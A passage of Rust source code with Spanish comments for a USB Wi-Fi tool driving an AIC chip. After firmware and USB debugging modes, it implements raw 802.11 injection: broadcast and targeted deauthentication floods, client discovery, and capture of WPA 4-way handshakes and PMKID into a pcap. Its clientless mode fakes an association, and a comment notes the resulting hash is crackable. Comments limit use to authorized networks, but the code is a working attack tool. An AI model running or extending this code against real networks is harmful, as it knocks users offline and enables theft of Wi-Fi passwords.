                Ok(n) => println!("  {label}: OK {n} B"),
                Err(e) => println!("  {label}: {e:?}"),
            }
        };
        println!("A) control GET_DESCRIPTOR + write 20B");
        let _ = h.read_control(0x80, 0x06, 0x0100, 0, &mut [0u8; 18], Duration::from_millis(500));
        tryw("A", ep_out(), &msg, 2000);
        println!("B) SET_INTERFACE(0,0) + write 20B");
        let _ = h.set_alternate_setting(0, 0);
        tryw("B", ep_out(), &msg, 2000);
        println!("C) write 1024 B de ceros");
        tryw("C", ep_out(), &vec![0u8; 1024], 3000);
        println!("D) write en EP 0x02");
        tryw("D", 0x02, &msg, 2000);
        println!("E) 20 intentos de 20B cada 700 ms (10 s)");
        for i in 0..20 {
            match h.write_bulk(ep_out(), &msg, Duration::from_millis(700)) {
                Ok(n) => { println!("  E#{i}: OK {n} B"); break; }
                Err(e) => println!("  E#{i}: {e:?}"),
            }
        }
        return;
    }

    // Modo resetcfg: forzar SET_CONFIGURATION (resetea el chip segun medicion),
    // reabrir handle SIN clear_halt y encadenar rom_boot si reenumera ROM 8D80.
    // aic_fw.exe resetcfg <fmacfw.bin> [base_hex]
    if std::env::args().nth(1).as_deref() == Some("resetcfg") {
        let fw = std::env::args().nth(2)
            .or_else(|| std::env::var("AIC_FMACFW").ok())
            .unwrap_or_default();
        let base_addr: u32 = std::env::args().nth(3)
            .and_then(|s| u32::from_str_radix(s.trim_start_matches("0x"), 16).ok())
            .unwrap_or(FW_FMAC_BASE);
        if fw.is_empty() {
            println!("usage: aic_fw.exe resetcfg <fmacfw.bin> [base_hex]");
            return;
        }
        println!("  PID antes: {found_pid:#06x}");
        let r = h.set_active_configuration(1);
        println!("  set_active_configuration(1) -> {r:?}");
        drop(h);
        std::thread::sleep(Duration::from_secs(3));
        let (h2, pid2) = match open_any() {
            Some(x) => x,
            None => { println!("  no reenumero tras SET_CONFIGURATION"); return; }
        };
        println!("  PID tras reset: {pid2:#06x} EP_OUT={:#04x} EP_IN={:#04x}", ep_out(), ep_in());
        if pid2 != PID_ROM {
            println!("  no estamos en ROM 8D80; no puedo rom_boot aqui");
            return;
        }
        let _ = h2.read_bulk(ep_in(), &mut buf, Duration::from_millis(50));
        if rom_boot(&h2, &fw, base_addr) {
            println!("  rom_boot ok -> revisa si reenumero 8D83");
        }
        return;
    }

    // Modo rst: reset USB + reabrir + probar escrituras de varios tamanos.
    // Sirve para saber si el ROM solo acepta bulk tras un port reset.
    if std::env::args().nth(1).as_deref() == Some("rst") {
        println!("  reset USB...");
        let _ = h.reset();
        drop(h);
        std::thread::sleep(Duration::from_secs(2));
        let (h2, pid) = match open_any() {
            Some(x) => x,
            None => { println!("  no reenumero tras el reset"); return; }
        };
        println!("  tras reset: PID={pid:#06x} EP_OUT={:#04x} EP_IN={:#04x}", ep_out(), ep_in());
        for (n, ms) in [(8usize, 2000u64), (64, 2000), (512, 4000), (1024, 4000), (512, 8000)] {
            let payload = vec![0x5au8; n];
            match h2.write_bulk(ep_out(), &payload, Duration::from_millis(ms)) {
                Ok(w) => println!("  write {n}B/{ms}ms -> OK ({w})"),
                Err(e) => println!("  write {n}B/{ms}ms -> {e:?}"),
            }
        }
        return;
    }

    // Modo raw: probar si el endpoint OUT acepta datos crudos (sin cabecera rwnx).
    // aic_fw.exe raw <bytes> [ms]
    if std::env::args().nth(1).as_deref() == Some("raw") {
        let n: usize = std::env::args().nth(2).and_then(|s| s.parse().ok()).unwrap_or(512);
        let ms: u64 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(3000);
        let payload = vec![0xa5u8; n];
        println!("raw write {n} bytes a EP {:#04x} (timeout {ms} ms)...", ep_out());
        match h.write_bulk(ep_out(), &payload, Duration::from_millis(ms)) {
            Ok(w) => println!("raw write OK ({w} bytes aceptados por el ROM)"),
            Err(e) => println!("raw write ERR: {e:?}"),
        }
        return;
    }

    // Modo desc: volcar configuracion/interfaces/endpoints reales del chip.
    if std::env::args().nth(1).as_deref() == Some("desc") {
        match h.device().device_descriptor() {
            Ok(d) => println!("device: vid={:04x} pid={:04x} class={:02x} bNumConfigurations={}",
                d.vendor_id(), d.product_id(), d.class_code(), d.num_configurations()),
            Err(e) => println!("device_descriptor ERR {e:?}"),
        }
        for ci in 0..2u8 {
            match h.device().config_descriptor(ci) {
                Ok(cd) => {
                    println!("config[{ci}] value={} num_interfaces={} max_power={}",
                        cd.number(), cd.num_interfaces(), cd.max_power());
                    for itf in cd.interfaces() {
                        for de in itf.descriptors() {
                            println!("  itf#{} alt={} class={:02x}/{:02x}/{:02x} num_ep={}",
                                de.interface_number(), de.setting_number(),
                                de.class_code(), de.sub_class_code(), de.protocol_code(),
                                de.num_endpoints());
                            for ep in de.endpoint_descriptors() {
                                println!("    ep addr={:#04x} dir={:?} transfer={:?} max_packet={}",
                                    ep.address(), ep.direction(), ep.transfer_type(), ep.max_packet_size());
                            }
                        }
                    }
                }
                Err(e) => println!("config[{ci}] ERR {e:?}"),
            }
        }
        return;
    }

    // Monitor mode: aic_fw.exe mon [freq] [seconds]
    let md = std::env::args().nth(1).unwrap_or_default();
    // AIC fullmac TX inyección (Solo redes propias/autorizadas; no FIRMWARE(8)).
    // No reutiliza TXWI/TXINFO de RT3070: usa USB data EP1 + `txdesc_api` AIC.
    // NO ejecutar contra terceros. Salida real NO se afirma hasta ver RX/TXDONE/monitor independiente.
    if md == "aic_deauth" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_deauth <BSSID> [count] [DA|broadcast] [reason] [delay_ms] [freq] [cfm]");
            return;
        };
        let count: u32 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(1);
        let da = match std::env::args().nth(4) {
            Some(s) if s.eq_ignore_ascii_case("broadcast") || s.is_empty() => [0xff; 6],
            Some(s) => match parse_mac(&s) { Some(m) => m, None => { println!("invalid DA MAC"); return; } },
            None => [0xff; 6],
        };
        let reason: u16 = std::env::args().nth(5).and_then(|s| s.parse().ok()).unwrap_or(7);
        let delay_ms: u64 = std::env::args().nth(6).and_then(|s| s.parse().ok()).unwrap_or(100);
        let freq: Option<u16> = std::env::args().nth(7).and_then(|s| s.parse().ok());
        let want_cfm = std::env::args().nth(8).as_deref() == Some("cfm");

        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if let Some(f) = freq {
            if !set_monitor_channel(&h, &mut buf, f) {
                println!("monitor channel {f} MHz: configuration failed");
                return;
            }
        }

        let frame = build_aic_deauth_frame(bssid, da, reason);
        // Igual que Linux `rwnx_start_monitor_if_xmit`: raw mgmt con fixed_rate.
        // Un deauth (0xc0) NO dispara need_cfm en el firmware; `cfm` lo fuerza.
        let status = if want_cfm {
            AIC_TXSTATUS_NEED_CFM
        } else {
            AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ
        };
        println!("AIC_DEAUTH bssid={} da={} reason={reason} x{count} frame={}B vif={vif} EP_DATA_OUT={:#04x} EP_DATA_OUT_MPS={} status_desc={status:#010x} cfm={want_cfm}",
            mac_str(&bssid), mac_str(&da), frame.len(), ep_data_out(),
            EP_DATA_OUT_MAX_PACKET.load(Ordering::Relaxed));
        println!("Solo redes propias/autorizadas; no afirma TXDONE/air hasta verificar RX independiente.");
        let mut written = 0u32;
        let mut txdone = 0u32;
        let mut ack = 0u32;
        for i in 0..count {
            let pkt = build_aic_data_packet(&frame, vif, 0xFF, status, TXU_CNTRL_MGMT);
            match send_aic_data(&h, &pkt, want_cfm) {
                Ok(cfm) => {
                    written += 1;
                    println!("[{i}] AIC data USB written {}B", pkt.len());
                    match cfm {
                        Some(c) => {
                            let done = c.tx_done();
                            if done { txdone += 1; }
                            if c.acknowledged() { ack += 1; }
                            println!("[{i}] AIC_TX_CFM type=0x12 status={} used_idx={} TXDONE={} retry={} sw_retry={} ACK={}",
                                c.status, c.used_idx, done, c.retry_required(), c.sw_retry_required(), c.acknowledged());
                        }
                        None if want_cfm => println!("[{i}] no USB_TYPE_CFG_DATA_CFM 0x12 in 500ms"),
                        None => {}
                    }
                }
                Err(e) => { println!("[{i}] AIC TX ERR {e}"); break; }
            }
            if delay_ms > 0 { std::thread::sleep(Duration::from_millis(delay_ms)); }
        }
        println!("{written}/{count} AIC deauth frames escritos al chip; TXDONE={txdone} ACK={ack}; no independent air verification");
        return;
    }
    // Prueba de ida y vuelta: probe request al AP propio + probe response por el
    // monitor vif. Demuestra TX al aire en la banda/canal pedidos sin hardware extra.
    if md == "aic_probe" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_probe <BSSID> <SSID> <freq> [secs]");
            return;
        };
        let ssid = std::env::args().nth(3).unwrap_or_default();
        let freq: u16 = std::env::args().nth(4).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let secs: u64 = std::env::args().nth(5).and_then(|s| s.parse().ok()).unwrap_or(3);
        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        let frame = build_aic_probe_req(bssid, MON_M, ssid.as_bytes());
        // Barrido de configuracion TX: mgmt_tx normal (auto rate) y fixed-rate
        // OFDM (6M/24M). El que reciba probe response es el valido en este canal.
        let variants: [(u32, &str); 3] = [
            (0, "auto (mgmt_tx)"),
            (AIC_TXSTATUS_FIXED_RATE | 4, "fixed 6M OFDM"),
            (AIC_TXSTATUS_FIXED_RATE | 8, "fixed 24M OFDM"),
        ];
        println!("AIC_PROBE bssid={} ssid={:?} freq={freq} frame={}B",
            mac_str(&bssid), ssid, frame.len());
        let mut db = vec![0u8; RX_URB_BUF];
        let mut winner = None;
        for (status, label) in variants {
            let pkt = build_aic_data_packet(&frame, vif, 0xFF, status, TXU_CNTRL_MGMT);
            match send_aic_data(&h, &pkt, false) {
                Ok(_) => println!("[tx] {label} status={status:#010x} pkt={}B escrito por EP{:#04x}",
                    pkt.len(), ep_data_out()),
                Err(e) => { println!("[tx] {label} ERR {e}"); continue; }
            }
            let dl = Instant::now() + Duration::from_secs(secs);
            let (mut total, mut from_ap, mut probe_rsp, mut to_us) = (0u32, 0u32, 0u32, 0u32);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                for (rf, _f) in rx_frames(&db, n) {
                    let fc = rf.fc;
                    let st = (fc >> 4) & 0xf;
                    total += 1;
                    if rf.a2 == bssid {
                        from_ap += 1;
                        if (fc & 0x0c) == 0 && st == 5 {
                            probe_rsp += 1;
                            if rf.a1 == MON_M { to_us += 1; }
                        }
                    }
                }
            }
            println!("AIC_PROBE_VARIANT {label}: total={total} from_ap={from_ap} probe_resp={probe_rsp} to_us={to_us}");
            if to_us > 0 && winner.is_none() {
                winner = Some((status, label));
            }
        }
        match winner {
            Some((status, label)) => println!(
                "AIC_PROBE_RESULT OK variant={label} status={status:#010x}: el AP {} respondio a NUESTRA MAC en {freq} MHz -> TX al aire CONFIRMADO",
                mac_str(&bssid)),
            None => println!(
                "AIC_PROBE_RESULT FAIL: el AP {} no respondio a ningun probe request en {freq} MHz",
                mac_str(&bssid)),
        }
        return;
    }
    // Action frame (0xd0): el firmware SI pide confirmacion para este subtipo.
    // TXDONE + ACK prueban que la radio transmitio y el AP respondio con ACK.
    if md == "aic_action" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_action <BSSID> <freq> [count]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let count: u32 = std::env::args().nth(4).and_then(|s| s.parse().ok()).unwrap_or(3);
        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        let frame = build_aic_action_frame(bssid, MON_M);
        println!("AIC_ACTION bssid={} freq={freq} frame={}B count={count}",
            mac_str(&bssid), frame.len());
        let (mut txdone, mut ack, mut cfms) = (0u32, 0u32, 0u32);
        for i in 0..count {
            let pkt = build_aic_data_packet(&frame, vif, 0xFF, AIC_TXSTATUS_NEED_CFM,
                TXU_CNTRL_MGMT | TXU_CNTRL_MGMT_ROBUST);
            match send_aic_data(&h, &pkt, true) {
                Ok(Some(c)) => {
                    cfms += 1;
                    if c.tx_done() { txdone += 1; }
                    if c.acknowledged() { ack += 1; }
                    println!("[{i}] AIC_TX_CFM status={} used_idx={} TXDONE={} retry={} sw_retry={} ACK={}",
                        c.status, c.used_idx, c.tx_done(), c.retry_required(),
                        c.sw_retry_required(), c.acknowledged());
                }
                Ok(None) => println!("[{i}] sin USB_TYPE_CFG_DATA_CFM 0x12 (500ms)"),
                Err(e) => { println!("[{i}] AIC TX ERR {e}"); break; }
            }
            std::thread::sleep(Duration::from_millis(150));
        }
        println!("AIC_ACTION_RESULT cfm={cfms}/{count} TXDONE={txdone} ACK={ack}");
        if ack > 0 {
            println!("TX al aire CONFIRMADO: el AP {} ACKeo nuestro Action frame en {freq} MHz", mac_str(&bssid));
        } else if txdone > 0 {
            println!("TX confirmado por firmware (TXDONE) en {freq} MHz; sin ACK del AP");
        } else {
            println!("SIN confirmacion del firmware; no se afirma TX");
        }
        return;
    }
    // E2E deauth sobre la red propia: descubre un cliente del AP por el monitor,
    // le manda deauth con SA=BSSID y observa si re-asocia. Solo red autorizada.
    if md == "aic_deauth_client" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_deauth_client <BSSID> <freq> [scan_secs] [count] [observe_secs] [fixed|cfm] [forced_client] [vifmac|bssid] [reason]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let scan_secs: u64 = std::env::args().nth(4).and_then(|s| s.parse().ok()).unwrap_or(8);
        let count: u32 = std::env::args().nth(5).and_then(|s| s.parse().ok()).unwrap_or(5);
        let observe_secs: u64 = std::env::args().nth(6).and_then(|s| s.parse().ok()).unwrap_or(10);
        let rate_mode = std::env::args().nth(7).unwrap_or_else(|| "fixed".to_string());
        let forced_client = std::env::args().nth(8).and_then(|s| parse_mac(&s));
        let reason: u16 = std::env::args().nth(10).and_then(|s| s.parse().ok()).unwrap_or(1);
        let vif_mac = match std::env::args().nth(9).as_deref() {
            Some("bssid") => bssid,
            Some(s) => parse_mac(s).unwrap_or(MON_M),
            None => MON_M,
        };
        // D-13: capturar EAPOL a .pcap (DLT 105) durante todo el flujo.
        let pcap_path = std::env::args()
            .nth(11)
            .unwrap_or_else(|| r"C:\Users\INdaHouse\AppData\Local\Temp\kilo\aic_eapol.pcap".to_string());
        // SSID en hex (arg 12) para la asociacion clientless (auth+assoc -> M1/PMKID).
        let ssid_hex = std::env::args().nth(12).unwrap_or_default();
        let ssid_fake: Vec<u8> = (0..ssid_hex.len() / 2)
            .filter_map(|i| u8::from_str_radix(ssid_hex.get(i * 2..i * 2 + 2)?, 16).ok())
            .collect();
        let mut pcap = std::fs::File::create(&pcap_path)
            .map(|mut f| {
                use std::io::Write;
                let _ = f.write_all(&pcap_global_header());
                f
            })
            .ok();
        let Some(pcap_file) = pcap else {
            println!("ERROR: no se pudo crear el pcap {pcap_path} (permisos o ruta)");
            std::process::exit(3);
        };
        pcap = Some(pcap_file);
        println!("AIC_DEAUTH_CLIENT pcap={pcap_path}");
        let Some(vif) = start_monitor_vif_mac(&h, &mut buf, vif_mac) else {
            println!("ERROR: no se pudo crear la vif monitor (WinUSB/driver)");
            std::process::exit(3);
        };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("ERROR: monitor channel {freq} MHz: configuration failed (canal fuera de banda o firmware sordo)");
            std::process::exit(3);
        }
        // Banda explicita: 2.4 GHz y 5 GHz se comportan distinto (canales,
        // clientes dual-band y reasociacion en la otra banda). Se registra.
        let band = if freq >= 4900 { "5g" } else { "2.4g" };
        println!("AIC_DEAUTH_CLIENT bssid={} freq={freq} band={band} scan={scan_secs}s count={count} observe={observe_secs}s vifmac={} reason={reason}",
            mac_str(&bssid), mac_str(&vif_mac));

        // 1) descubrir clientes del AP (data frames con a1/a2 = BSSID) y volcar
        //    al pcap TODA trama del AP (a1/a2/a3) para que el .pcap no quede vacio.
        let mut db = vec![0u8; RX_URB_BUF];
        let mut cands: Vec<([u8; 6], u32)> = Vec::new();
        let (mut seen, mut ap_frames) = (0u32, 0u32);
        let mut rsn_ie: Option<Vec<u8>> = None;
        let scan_for = |h: &DeviceHandle<Context>, db: &mut [u8], pcap: &mut Option<std::fs::File>,
                        cands: &mut Vec<([u8; 6], u32)>, seen: &mut u32, ap_frames: &mut u32,
                        rsn: &mut Option<Vec<u8>>, secs: u64| {
            let dl = Instant::now() + Duration::from_secs(secs);
            let (mut urbs, mut max_per_urb, mut cfg, mut short, mut truncated) = (0u32, 0usize, 0u32, 0u32, 0u32);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), db, Duration::from_millis(300)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                urbs += 1;
                let mut per_urb = 0usize;
                let mut it = rx_frames(db, n);
                for (rf, f) in it.by_ref() {
                    per_urb += 1;
                    if rf.a1 == bssid || rf.a2 == bssid || rf.a3 == bssid {
                        *ap_frames += 1;
                        if let Some(pf) = pcap.as_mut() {
                            use std::io::Write;
                            let _ = pf.write_all(&pcap_pkt_header(f.len()));
                            let _ = pf.write_all(f);
                        }
                        if rsn.is_none() && (rf.fc & 0x0c) == 0 && rf.a3 == bssid {
                            let st = (rf.fc >> 4) & 0xf;
                            if st == 8 || st == 5 {
                                if let Some(ie) = parse_rsn_ie(f) { *rsn = Some(ie); }
                            }
                        }
                    }
                    if (rf.fc & 0x0c) == 0x08 { *seen += 1; }
                    let other = peer_candidate(rf.fc, rf.a1, rf.a2, rf.a3, bssid);
                    if let Some(m) = other {
                        if let Some(e) = cands.iter_mut().find(|(c, _)| *c == m) {
                            e.1 += 1;
                        } else {
                            cands.push((m, 1));
                        }
                    }
                }
                cfg += it.cfg;
                short += it.short;
                truncated += it.truncated;
                max_per_urb = max_per_urb.max(per_urb);
            }
            println!("AIC_RX_URBS urbs={urbs} max_per_urb={max_per_urb} cfg={cfg} short={short} truncated={truncated}");
        };
        scan_for(&h, &mut db, &mut pcap, &mut cands, &mut seen, &mut ap_frames, &mut rsn_ie, scan_secs);
        println!("AIC_DEAUTH_CLIENT data_frames={seen} ap_frames={ap_frames} candidates={}", cands.len());
        print_candidates(&cands);
        if let Some(c) = rsn_ie.as_deref().and_then(rsn_caps) {
            println!("AIC_DEAUTH_CLIENT rsn_caps=0x{c:04x} mfpc={} mfpr={}",
                (c & 0x0080) != 0, (c & 0x0040) != 0);
        }
        if let Some(ie) = rsn_ie.as_deref() {
            let akms = rsn_akms(ie);
            let has = |t: u8| akms.contains(&t);
            // akm_psk=1/akm_sae=1 lo consume usb_raw para el mensaje honesto.
            println!("AIC_DEAUTH_CLIENT rsn akms={:?} akm_psk={} akm_sae={} akm_8021x={}",
                akms, has(2) as u8, has(8) as u8, has(1) as u8);
            if has(8) && !has(2) {
                println!("  AVISO: el AP anuncia SOLO SAE (WPA3): un cliente hara SAE, no el 4-way PSK; el handshake PSK puede no aparecer.");
            } else if has(8) {
                println!("  AVISO: el AP anuncia SAE + PSK (transicion): si el cliente elige SAE no habra M1/M2 PSK.");
            }
        }
        // 1b) sin cliente visible: deauth broadcast (SA=BSSID) para forzar la
        //     reconexion de los clientes y re-escanear.
        if cands.is_empty() && forced_client.is_none() {
            println!("AIC_DEAUTH_CLIENT sin clientes; deauth broadcast x{count} para forzar reconexion");
            let bf = build_aic_mgmt_frame(0x00C0, [0xff; 6], bssid, bssid, &reason.to_le_bytes());
            let bstatus = AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ;
            for _ in 0..count {
                let pkt = build_aic_data_packet(&bf, vif, 0xFF, bstatus, TXU_CNTRL_MGMT);
                let _ = send_aic_data(&h, &pkt, false);
                std::thread::sleep(Duration::from_millis(60));
            }
            scan_for(&h, &mut db, &mut pcap, &mut cands, &mut seen, &mut ap_frames, &mut rsn_ie, 6);
            println!("AIC_DEAUTH_CLIENT tras broadcast: data_frames={seen} ap_frames={ap_frames} candidates={}", cands.len());
            print_candidates(&cands);
        }
        // 1c) clientless: sin clientes, asociarse como cliente falso para provocar
        //     el EAPOL M1 (PMKID) sin depender de un cliente real.
        if cands.is_empty() && forced_client.is_none() && !ssid_fake.is_empty() {
            let sta = vif_mac;
            println!("AIC_DEAUTH_CLIENT clientless: auth+assoc como {} (ssid={:?}) para capturar M1/PMKID",
                mac_str(&sta), String::from_utf8_lossy(&ssid_fake));
            let auth = build_aic_mgmt_frame(0x00B0, bssid, sta, bssid, &[0, 0, 1, 0, 0, 0]);
            let pkt = build_aic_data_packet(&auth, vif, 0xFF, AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
            let _ = send_aic_data(&h, &pkt, true);
            std::thread::sleep(Duration::from_millis(150));
            let assoc = build_aic_assoc_req(bssid, sta, &ssid_fake, rsn_ie.as_deref());
            let pkt = build_aic_data_packet(&assoc, vif, 0xFF, AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
            let _ = send_aic_data(&h, &pkt, true);
            // EAPOL-Start x3 para SOLICITAR M1/PMKID (algunos APs no lo dan sin
            // este empujon; hcxdumptool hace lo mismo). Tras el assoc, ~100 ms.
            std::thread::sleep(Duration::from_millis(100));
            let eapstart = build_aic_eapol_start(bssid, sta);
            for _ in 0..3 {
                let pkt = build_aic_data_packet(&eapstart, vif, 0xFF, AIC_TXSTATUS_NEED_CFM, TXU_CNTRL_MGMT);
                let _ = send_aic_data(&h, &pkt, true);
                std::thread::sleep(Duration::from_millis(100));
            }
            let (mut eapol, mut m1, mut assoc_ok) = (0u32, 0u32, 0u32);
            let dl2 = Instant::now() + Duration::from_secs(observe_secs);
            while Instant::now() < dl2 {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                for (rf, f) in rx_frames(&db, n) {
                let involves = rf.a1 == bssid || rf.a2 == bssid || rf.a1 == sta || rf.a2 == sta;
                if !involves { continue; }
                if let Some(pf) = pcap.as_mut() {
                    use std::io::Write;
                    let _ = pf.write_all(&pcap_pkt_header(f.len()));
                    let _ = pf.write_all(f);
                }
                let st = (rf.fc >> 4) & 0xf;
                if (rf.fc & 0x0c) == 0 && st == 1 && rf.a1 == sta {
                    // Solo una asociacion ACEPTADA (status=0) cuenta como ok:
                    // antes se contaba aunque el AP la rechazara.
                    let status = if f.len() >= 28 { u16::from_le_bytes([f[26], f[27]]) } else { 0xffff };
                    println!("  [rx] assoc response -> {} status={status}", mac_str(&sta));
                    if status == 0 { assoc_ok += 1; }
                }
                let hlen = 24 + if st == 8 || st == 12 { 2 } else { 0 };
                if f.len() >= hlen + 8
                    && f[hlen] == 0xaa && f[hlen + 1] == 0xaa && f[hlen + 2] == 0x03
                    && f[hlen + 3] == 0x00 && f[hlen + 4] == 0x00 && f[hlen + 5] == 0x00
                    && f[hlen + 6] == 0x88 && f[hlen + 7] == 0x8e
                {
                    eapol += 1;
                    let eb = hlen + 8;
                    if f.len() >= eb + 7 {
                        let etype = f[eb + 1];
                        let ki = u16::from_be_bytes([f[eb + 5], f[eb + 6]]);
                        let is_m1 = etype == 3 && eapol_key_kind(ki).0;
                        println!("  [rx] EAPOL type={etype} keyinfo=0x{ki:04x} m1={is_m1}");
                        if is_m1 { m1 += 1; }
                    }
                }
                }
            }
            println!("AIC_DEAUTH_CLIENT clientless_result assoc={assoc_ok} eapol={eapol} m1={m1}");
            if m1 > 0 {
                println!("  M1 capturado: si incluye PMKID, el .22000 es crackeable sin cliente real.");
            } else if assoc_ok == 0 {
                println!("  DIAGNOSTICO: el AP no acepto la asociacion falsa (sin assoc response); puede requerir PMF/SAE o rechazar clientes desconocidos.");
            } else {
                println!("  DIAGNOSTICO: asociacion aceptada pero sin M1 (AP sin PMKID en M1 o no inicia 4-way con este cliente).");
            }
            return;
        }
        cands.sort_by(|a, b| b.1.cmp(&a.1));
        for (m, c) in cands.iter().take(5) {
            println!("  client {} frames={c}", mac_str(m));
        }
        // 1.0.108 multi-candidato: hasta 3 clientes en orden de tramas
        // (antes solo el #1); se para en cuanto uno da pareja M1+M2.
        let targets = pick_targets(&cands, forced_client);
        if targets.is_empty() {
            println!("AIC_DEAUTH_CLIENT_RESULT no client found: {ap_frames} tramas del AP en {freq} MHz, 0 clientes");
            if ap_frames == 0 {
                println!("  DIAGNOSTICO: el AP no se ve en {freq} MHz (banda {band}); ese BSSID puede pertenecer a la otra banda del mismo SSID o el canal es incorrecto.");
            } else {
                println!("  DIAGNOSTICO: el AP se ve pero sin clientes asociados/trafico; acerca un cliente o espera actividad.");
            }
            return;
        }
        if let Some(m) = forced_client {
            println!("AIC_DEAUTH_CLIENT using forced client {}", mac_str(&m));
        }
        let mfpr = rsn_ie.as_deref().and_then(rsn_caps).map(|c| c & 0x0040 != 0).unwrap_or(false);
        for (ci, (client_t, cand_frames)) in targets.iter().enumerate() {
        let client = *client_t;
        if targets.len() > 1 {
            println!("AIC_DEAUTH_CLIENT candidato {}/{}: {} (frames={})", ci + 1, targets.len(), mac_str(&client), cand_frames);
        }

        // 2) deauth + observacion EN CICLOS. Un unico deauth seguido de una
        //    ventana corta puede quedarse en "M1 sin M2": el AP reintenta el
        //    4-way y el cliente no contesta (duerme, cambia de banda, o su M2 no
        //    se recibe). En vez de dar la captura por perdida, se re-dirige el
        //    deauth y se abre otra ventana, hasta 3 ciclos o hasta tener el M2
        //    REAL del cliente (m2_client), que es lo que hace crackeable el
        //    handshake. `fixed` usa el mismo rate OFDM que el probe que si llego
        //    al aire; `cfm` pide confirmacion al firmware (status_desc bit31).
        let use_cfm = rate_mode == "cfm";
        let status = if use_cfm {
            AIC_TXSTATUS_NEED_CFM
        } else {
            AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ
        };
        let frame = build_aic_deauth_frame(bssid, client, reason);

        #[derive(Default)]
        struct RxStats {
            client_frames: u32, assoc_req: u32, data_after: u32, probes: u32,
            eapol: u32, m1: u32, m2: u32, m3: u32,
            // M2 enviado POR el cliente objetivo (a2 = client): el unico que
            // empareja con su M1. El m2 global puede ser de otro STA del AP.
            m1_client: u32, m2_client: u32,
            shown: u32,
        }
        let drain_rx = |h: &DeviceHandle<Context>, db: &mut [u8], pcap: &mut Option<std::fs::File>,
                        s: &mut RxStats, ms: u64| {
            let dl = Instant::now() + Duration::from_millis(ms);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), db, Duration::from_millis(120)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                for (rf, f) in rx_frames(db, n) {
                let involves = rf.a1 == client || rf.a2 == client;
                let involves_ap = rf.a1 == bssid || rf.a2 == bssid || rf.a3 == bssid;
                if !involves && !involves_ap { continue; }
                if involves { s.client_frames += 1; }
                if let Some(pf) = pcap.as_mut() {
                    use std::io::Write;
                    let _ = pf.write_all(&pcap_pkt_header(f.len()));
                    let _ = pf.write_all(f);
                }
                let ft = (rf.fc >> 2) & 3;
                let st = (rf.fc >> 4) & 0xf;
                if s.shown < 12 {
                    s.shown += 1;
                    println!("  [rx] fc=0x{:04x} t={ft}/{st} a1={} a2={} len={}",
                        rf.fc, mac_str(&rf.a1), mac_str(&rf.a2), rf.len);
                }
                if ft == 0 && (st == 0 || st == 2) && rf.a2 == client && rf.a1 == bssid {
                    s.assoc_req += 1;
                    println!("  [rx] {} assoc/reassoc (st={st}) -> AP {} len={}",
                        mac_str(&client), mac_str(&bssid), rf.len);
                }
                if ft == 0 && st == 4 && rf.a2 == client { s.probes += 1; }
                if ft == 2 && involves { s.data_after += 1; }
                if let Some((etype, ki)) = eapol_key(f, rf.fc) {
                    if etype == 3 {
                        s.eapol += 1;
                        // Key Info (BE): bit7 ACK, bit8 MIC, bit6 Install.
                        // El MIC es 0x0100; 0x0008 es "Key Type" (pairwise) y no
                        // debe usarse (bug: M1 se contaba como M3).
                        let (is_m1, is_m2, is_m3) = eapol_key_kind(ki);
                        if is_m1 {
                            s.m1 += 1;
                            if rf.a1 == client && rf.a2 == bssid { s.m1_client += 1; }
                        }
                        if is_m2 {
                            s.m2 += 1;
                            if rf.a1 == bssid && rf.a2 == client { s.m2_client += 1; }
                        }
                        if is_m3 { s.m3 += 1; }
                        println!("  [rx] EAPOL-Key keyinfo=0x{ki:04x} a1={} a2={} m1={is_m1} m2={is_m2} m3={is_m3}",
                            mac_str(&rf.a1), mac_str(&rf.a2));
                    }
                }
                }
            }
        };
        // Envia n deauth al cliente. `sent` = escritos al chip; `txdone` =
        // confirmados por el firmware (solo en modo cfm: fixed-rate NO confirma
        // ACK, se registra como enviado, nunca como entregado).
        let send_deauth = |h: &DeviceHandle<Context>, n: u32, txdone: &mut u32, sent: &mut u32| {
            for i in 0..n {
                let pkt = build_aic_data_packet(&frame, vif, 0xFF, status, TXU_CNTRL_MGMT);
                match send_aic_data(h, &pkt, use_cfm) {
                    Ok(Some(c)) => {
                        if c.tx_done() { *txdone += 1; }
                        *sent += 1;
                        println!("[{i}] deauth -> {} TXDONE={} status={} ({}B)",
                            mac_str(&client), c.tx_done(), c.status, pkt.len());
                    }
                    Ok(None) if use_cfm => println!("[{i}] deauth -> {} sin CFM", mac_str(&client)),
                    Ok(None) => {
                        *sent += 1;
